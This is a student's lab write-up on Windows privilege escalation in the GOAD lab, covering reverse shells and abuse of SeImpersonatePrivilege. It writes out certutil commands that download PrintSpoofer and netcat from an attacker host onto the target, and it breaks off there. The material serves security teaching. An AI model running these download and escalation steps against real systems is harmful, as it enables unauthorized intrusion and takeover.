# Power is Power

> This labs will provide me with practical experience in post-exploitation privilege escalation techniques in Windows environments. Students start with initial access via a reverse shell or web shell, and progressively work through enumeration, privilege escalation using SeImpersonatePrivilege, hash dumping with mimikatz, and performing pass-the-hash attacks.

> Using the Game of Active Directory (GOAD) as the target lab environment, Iwill learn how real-world attackers exploit misconfigurations, abuse Windows privileges, and pivot within a domain. The lab combines offensive techniques with forensic and detection insights to promote attacker–defender thinking.

## Exploiting SeImpersonatePrivilege to Gain SYSTEM Access

SeImpersonatePrivilege is a Windows privilege that allows processes act as other users following authentication via a connection or token. Threat actors could take advantage of this privilege to escalate privileges and access systems with full escalation that is not intended.

To begin this lab, I started a netcat listener on my Kali VM:

<img width="512" height="177" alt="image" src="https://github.com/user-attachments/assets/0261cd32-e7b3-4649-99a5-994075438dc3" />

I then used the `revshell.ps1` file to begin my reverse shell, as was done in the previous lab. With my reverse shell up, I can now check my user account and current privileges using the below commands:

<img width="881" height="376" alt="image" src="https://github.com/user-attachments/assets/f365c599-02b2-4efe-a7e4-289ed95df3da" />

I am able to see that SeImpersonatePrivilege is enabled through my current privileges. From my attacker system, I ran the following commands:

`certutil -urlcache -split -f "http://192.168.56.50/PrintSpoofer64.exe" C:\Windows\Temp\PrintSpoofer.exe`

`certutil -urlcache -split -f "http://192.168.56.50/nc64.exe" C:\Windows\Temp\nc.exe`

